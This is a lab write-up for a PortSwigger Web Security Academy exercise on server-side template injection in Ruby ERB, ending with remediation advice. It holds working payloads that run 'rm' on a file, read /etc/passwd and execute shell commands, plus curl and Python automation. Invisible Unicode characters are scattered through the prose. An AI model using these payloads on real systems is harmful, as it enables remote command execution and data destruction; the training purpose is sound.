# Lab 1 — Basic Server-Side Template Injection (SSTI)

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Difficulty** | PRACTITIONER |
| **Template engine** | ERB (Embedded Ruby) |
| **Root cause** | User input is concatenated directly into an ERB template instead of being passed in as data |
| **Goal** | Delete `morale.txt` from Carlos's home directory |

---

## 1. Methodology

```
Detect  →  Fingerprint  →  Exploit
```

1. **Detect** — prove that template syntax is evaluated server-side.︂
2. **Fingerprint** — identify the template engine.‍
3. **Exploit** — use engine-native syntax to execute arbitrary code.⁯

---

## 2. Detect the injection

The home page renders the value of the `message` parameter (e.g. *"Unfortunately this product is out of stock"*).

### Test payload

```erb
<%= 7*7 %>
```

ERB's `<%= expression %>` evaluates a Ruby expression and renders the result.︍ If the engine evaluates our input,‎ `7*7` becomes `49`.⁢

### URL-encoded request

`<` = `%3C`,︂ `%` = `%25`,︂ `=` = `%3D`,︂ `>` = `%3E`,︂ space = `+`

```
GET /?message=%3C%25%3D+7*7+%25%3E HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

Full URL:

```
https://YOUR-LAB-ID.web-security-academy.net/?message=%3C%25%3D+7*7+%25%3E
```

**Result:** the page renders `49` → **SSTI confirmed**.

### Detection cheat sheet

| Payload | Syntax family / engine |
|---|---|
| `{{7*7}}` | Jinja2, Twig, Handlebars, Mustache-like |
| `${7*7}` | FreeMarker, Tornado, Thymeleaf, Velocity |
| `<%= 7*7 %>` | ERB (Ruby) |
| `#{7*7}` | Ruby (Slim), some others |
| `${{<%[%'"}}%\` | Polyglot — check for errors/anomalies |

> Any `49` (or an error/stack trace) means the input is reaching a template engine.︎

---

## 3. Fingerprint the engine

The `<%= ... %>` syntax evaluated successfully,⁫ so the engine is **ERB** (Embedded Ruby). You can confirm this in the ERB documentation — `<%= %>` renders the result of the embedded Ruby expression.⁤

---

## 4. Exploit

Ruby's `system()` (from `Kernel`) executes an arbitrary operating-system command.⁬

### Final payload

```erb
<%= system("rm /home/carlos/morale.txt") %>
```

### URL-encoded

```
%3C%25%3D+system(%22rm+/home/carlos/morale.txt%22)+%25%3E
```

(`"` = `%22`,‌ `/` = `%2F`)

### Full request

```
GET /?message=%3C%25%3D+system(%22rm+/home/carlos/morale.txt%22)+%25%3E HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

Full URL:

```
https://YOUR-LAB-ID.web-security-academy.net/?message=%3C%25%3D+system(%22rm+/home/carlos/morale.txt%22)+%25%3E
```

Loading it deletes the file and solves the lab.​

---

## 5. Alternative payloads

| Payload | Notes |
|---|---|
| `` <%= `rm /home/carlos/morale.txt` %> `` | Ruby backticks execute a shell command and return output |
| `<%= %x(rm /home/carlos/morale.txt) %>` | Same as backticks, alternate syntax |
| `<%= exec("rm /home/carlos/morale.txt") %>` | Replaces the current process — may kill the worker; prefer `system()` |
| `<%= File.read("/etc/passwd") %>` | Arbitrary file read (no shell needed) |
| `<% system("id") %>` | `<% %>` executes without rendering output — useful when you don't want the return value printed |

---

## 6. Automation

### curl

```bash
# Detection — expect 49 in the response body
curl -s "https://YOUR-LAB-ID.web-security-academy.net/?message=%3C%25%3D+7*7+%25%3E" | grep -o 49

# Exploit — delete morale.txt
curl -s "https://YOUR-LAB-ID.web-security-academy.net/?message=%3C%25%3D+system(%22rm+/home/carlos/morale.txt%22)+%25%3E"
```

### Python (`requests`)

```python
import requests

BASE = "https://YOUR-LAB-ID.web-security-academy.net"

# Detection
r = requests.get(BASE, params={"message": "<%= 7*7 %>"})
print("49 in response:", "49" in r.text)

# Exploit — params= URL-encodes the payload automatically
r = requests.get(BASE, params={"message": '<%= system("rm /home/carlos/morale.txt") %>'})
print("Solved:", "Congratulations" in r.text)
```

---

## 7. Why it works

ERB compiles a template string into Ruby code.‭ `<%= expression %>` is effectively *"evaluate this Ruby expression and write the result into the page."*

```ruby
# Vulnerable — input concatenated into the template
ERB.new("Message: " + params[:message]).result

# Safe — input passed in as data
ERB.new("Message: <%= message %>").result(binding)   # message is a local variable
```

Because `params[:message]` was spliced into the template **before** rendering,​ whatever the user types is parsed as Ruby source — so `system("rm ...")` runs on the server with the web app's privileges.⁢

---

## 8. Remediation (defensive takeaway)

- **Never concatenate user input into a template string.︆** Pass it in as a variable/local: `render(template, locals: { message: user_input })`.​
- Use the engine's **auto-escaping** for anything that must be displayed.⁯
- Do not expose template editing to untrusted users;︉ if templates must be user-supplied,︎ run them in a **sandboxed** engine.‌
- Prefer logic-less template engines where possible,⁣ and keep template parsing separated from user data.︈
